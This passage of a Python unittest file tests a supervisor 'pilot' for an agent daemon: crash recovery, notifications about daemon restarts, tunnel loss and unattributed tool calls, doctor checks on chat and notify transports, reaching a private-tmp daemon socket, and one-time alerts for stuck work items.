        self.assertTrue(told[0].startswith("[NOTIFY_TEMPLATE_MISMATCH DOT-A] "), told[0])
        self.assertIn(f"the pinned {old} cannot fill", told[0])
        self.assertIn("re-pin: ", told[0])
        for stdout in outs:
            self.assertIn("PILOT_NOTIFY_UNFILLED dot=DOT-A missing=task", stdout)

    def test_run_survives_a_crashed_tick_and_reads_a_re_pinned_config_on_the_next(self):
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic"],
                        self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        cfg_path = os.path.join(self.pilot_dir, "config.json")
        saved = {s: signal.getsignal(s) for s in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP)}
        self.addCleanup(lambda: [signal.signal(s, h) for s, h in saved.items()])
        seen = []

        def tick(cfg, pilot_dir):
            seen.append(cfg["cooldown_min"])
            if len(seen) == 1:
                _write_json(cfg_path, dict(cfg, cooldown_min=77))   # the owner re-pins while `run` keeps going
                raise RuntimeError("watch crashed")
            return 0

        buf = io.StringIO()
        args = argparse.Namespace(pilot_dir=self.pilot_dir, interval=None, max_ticks=2)
        with mock.patch.object(dp, "_run_once_locked", side_effect=tick), mock.patch.object(dp.time, "sleep"), \
                contextlib.redirect_stdout(buf):
            self.assertEqual(dp.cmd_run(args), 0)
        self.assertIn("PILOT_TICK_ERROR RuntimeError: watch crashed", buf.getvalue())
        self.assertEqual(seen, [10, 77])

    # -- inventory 11 and 12: restarts, tunnel loss and unattributed calls reach a person ------------------------

    def _daemon_log(self):
        _state, cfg_path = self._fake_wgpt_daemon(exited=0)
        cfg = _read_json(cfg_path)
        data_dir = cfg["daemon_health"]["data_dir"]
        log = os.path.join(data_dir, "app.log")
        pathlib.Path(log).write_text("2026-12-04T08:00:00.000Z  info   daemon tunnel connected\n", encoding="utf-8")
        rt_path = os.path.join(data_dir, "runtime.json")
        _write_json(rt_path, dict(_read_json(rt_path), instance_id="inst-1"))
        return cfg_path, cfg, data_dir, log, rt_path

    def _log(self, log, *messages):
        with open(log, "a", encoding="utf-8") as fh:
            for msg in messages:
                fh.write(f"2026-12-04T09:45:40.454Z  warn   {msg}\n")

    def test_once_tells_a_person_about_daemon_restarts_tunnel_loss_and_unattributed_calls(self):
        cfg_path, cfg, _data_dir, log, rt_path = self._daemon_log()
        notes = os.path.join(self.tmp, "notes.log")
        cfg["notify"] = {"mode": "command", "command": _append_cmd(notes)}
        _write_json(cfg_path, cfg)
        self.assertEqual(run_pilot(["once"], self.pilot_dir).returncode, 0)
        self.assertEqual(_lines(notes), [])   # what the log held before the pilot first looked is not news
        self._log(log, "daemon tunnel: WARN poll failed; backing off: controlplane client: unexpected status 503: "
                       "tunnel_transport_unavailable",
                  *["request attribution: no page evidence for wfr_1 within 20000ms; filing exec_command under "
                    "Unattributed activity"] * 2)
        _write_json(rt_path, dict(_read_json(rt_path), instance_id="inst-2"))   # killed and restarted: no stop line
        out = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        told = {line.split("]", 1)[0] + "]": line for line in _lines(notes)}
        self.assertEqual(sorted(told), ["[DAEMON_RESTARTED DOT-A]", "[DAEMON_TUNNEL DOT-A]", "[DAEMON_UNATTRIBUTED DOT-A]"])
        self.assertIn("without a clean stop", told["[DAEMON_RESTARTED DOT-A]"])
        self.assertIn("2 tool call(s)", told["[DAEMON_UNATTRIBUTED DOT-A]"])
        self._log(log, "daemon tunnel: the connection timed out; the client is retrying")
        self.assertEqual(run_pilot(["once"], self.pilot_dir).returncode, 0)
        self.assertEqual(len(_lines(notes)), 3)   # the same kind again within the cooldown

    def test_daemon_restart_is_named_clean_or_killed_and_the_pilots_own_restart_is_not_news(self):
        _cfg_path, cfg, _data_dir, log, rt_path = self._daemon_log()
        ledger = {}
        self.assertEqual(dp._wgpt_daemon_events(cfg, ledger, "DOT-A"), [])
        self._log(log, "daemon inst-1 stopping")
        _write_json(rt_path, dict(_read_json(rt_path), instance_id="inst-2"))
        events = dp._wgpt_daemon_events(cfg, ledger, "DOT-A")
        self.assertEqual([e[0] for e in events], ["restart"])
        self.assertIn("after a clean stop", events[0][2])
        ledger["last_heal_at"] = dp._now_iso()   # the pilot's own heal ran after its last look
        _write_json(rt_path, dict(_read_json(rt_path), instance_id="inst-3"))
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            self.assertEqual(dp._wgpt_daemon_events(cfg, ledger, "DOT-A"), [])
        self.assertIn("PILOT_DAEMON_RESTART dot=DOT-A by=pilot", buf.getvalue())
        # the daemon rotates app.log to app.log.1 between two looks: the end of the old file still counts
        self._log(log, "daemon tunnel: the connection timed out; the client is retrying")
        os.rename(log, log + ".1")
        self._log(log, "request attribution: no page evidence for x within 20000ms; filing exec under Unattributed activity")
        self.assertEqual(sorted(e[0] for e in dp._wgpt_daemon_events(cfg, ledger, "DOT-A")), ["tunnel", "unattributed"])

    # -- inventory 14 and 8: doctor checks that chat and notify can deliver ------------------------------------

    def test_doctor_fails_a_chat_or_notify_transport_that_cannot_deliver(self):
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic"],
                        self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        cfg_path = os.path.join(self.pilot_dir, "config.json")
        not_exec = os.path.join(self.tmp, "notify.sh")
        pathlib.Path(not_exec).write_text("#!/bin/sh\n", encoding="utf-8")
        os.chmod(not_exec, 0o644)

        def doctor(chat, notify):
            _write_json(cfg_path, dict(_read_json(cfg_path), chat=chat, notify=notify))
            out = run_pilot(["doctor", "--json"], self.pilot_dir)
            return {c["check"]: c for c in json.loads(out.stdout)["checks"]}

        bad = doctor({"transport": "command", "command": [os.path.join(self.tmp, "no-such-bin"), "{text}"]},
                     {"mode": "command", "command": [not_exec, "{text}"]})
        self.assertFalse(bad["chat_transport"]["ok"])
        self.assertIn("not found", bad["chat_transport"]["detail"])
        self.assertFalse(bad["notify_mode"]["ok"])
        self.assertIn("not executable", bad["notify_mode"]["detail"])
        good = doctor({"transport": "command", "command": _append_cmd(os.path.join(self.tmp, "c.log"))},
                      {"mode": "command", "command": _append_cmd(os.path.join(self.tmp, "n.log"))})
        self.assertTrue(good["chat_transport"]["ok"], good["chat_transport"])
        self.assertTrue(good["notify_mode"]["ok"], good["notify_mode"])
        with socket.socket() as probe:
            probe.bind(("127.0.0.1", 0))
            closed_port = probe.getsockname()[1]
        aside = {"transport": "aside", "target_url": "https://chatgpt.com/dots/abc"}
        down = doctor(dict(aside, cdp_url=f"http://127.0.0.1:{closed_port}"), {"mode": "stdout"})
        self.assertFalse(down["chat_transport"]["ok"])
        self.assertIn(f"--remote-debugging-port={closed_port}", down["chat_transport"]["detail"])
        port = self._serve(served_path=os.devnull)
        up = doctor(dict(aside, cdp_url=f"http://127.0.0.1:{port}"), {"mode": "stdout"})
        self.assertTrue(up["chat_transport"]["ok"], up["chat_transport"])

    # -- owner case 3: a PrivateTmp daemon's socket is reached through its mount namespace ----------------------

    def test_terminal_reaches_a_private_tmp_daemon_through_its_mount_namespace(self):
        _state, cfg_path = self._fake_wgpt_daemon(exited=1)
        cfg = _read_json(cfg_path)
        data_dir = cfg["daemon_health"]["data_dir"]
        saw = os.path.join(self.tmp, "cli-saw.json")
        cli = os.path.join(self.tmp, "recording_wgpt.py")
        pathlib.Path(cli).write_text(
            "import json, os, stat, sys\n"
            "d = sys.argv[sys.argv.index('--data-dir') + 1]\n"
            "rt = os.path.join(d, 'runtime.json')\n"
            f"json.dump({{'data_dir': d, 'runtime': json.load(open(rt)), 'mode': stat.S_IMODE(os.stat(rt).st_mode)}}, open({saw!r}, 'w'))\n"
            "print(json.dumps({'reserved': 0, 'limit': 64, 'sessions': []}))\n", encoding="utf-8")
        cfg["daemon_health"]["wgpt_cli"] = [sys.executable, cli]
        # the unit's own /tmp: the socket's folder does not exist in this mount namespace
        rt = dict(dp._wgpt_runtime(data_dir), socket_path="/tmp/wgpt-unit-private-0/s")
        ns_sock = f"/proc/{rt['pid']}/root/tmp/wgpt-unit-private-0/s"
        real_exists = os.path.exists
        with mock.patch.object(dp.os.path, "exists", side_effect=lambda p: p == ns_sock or real_exists(p)):
            doc, err = dp._wgpt_terminal(cfg, data_dir, rt, "status")
        self.assertIsNone(err)
        self.assertEqual(doc["limit"], 64)
        got = _read_json(saw)
        self.assertNotEqual(got["data_dir"], data_dir)
        self.assertEqual(got["runtime"]["socket_path"], ns_sock)
        self.assertEqual(got["runtime"]["pid"], rt["pid"])
        self.assertEqual(got["mode"], 0o600)
        self.assertFalse(os.path.exists(got["data_dir"]))   # the private copy is gone afterwards
        doc, err = dp._wgpt_terminal(cfg, data_dir, rt, "status")   # no such namespace path either
        self.assertIsNone(doc)
        self.assertEqual(err, "control socket unreachable")

    # -- inventory 7 (pilot side): stuck work the monitor reports reaches a person once ----------------------

    def test_once_forwards_each_stuck_loop_item_once(self):
        notes = os.path.join(self.tmp, "notes.log")
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic",
                         "--notify-mode", "command", "--notify-cmd", json.dumps(_append_cmd(notes))], self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        spath = os.path.join(self.ops_base, "loops", "DOT-A", "work.state.json")
        _write_json(spath, dict(_read_json(spath), blocked=[{
            "id": "item-1", "key": "ship the report", "title": "ship the report",
            "blocked_at": "2020-01-01T00:00:00Z", "reason": "needs the owner's signing key"}]))
        for _ in range(2):
            out = run_pilot(["once"], self.pilot_dir)
            self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        stuck = [line for line in _lines(notes) if line.startswith("[STUCK DOT-A]")]
        self.assertEqual(len(stuck), 1, _lines(notes))
        self.assertIn("item-1", stuck[0])
        self.assertIn("loop enqueue DOT-A work", stuck[0])


if __name__ == "__main__":
    unittest.main()
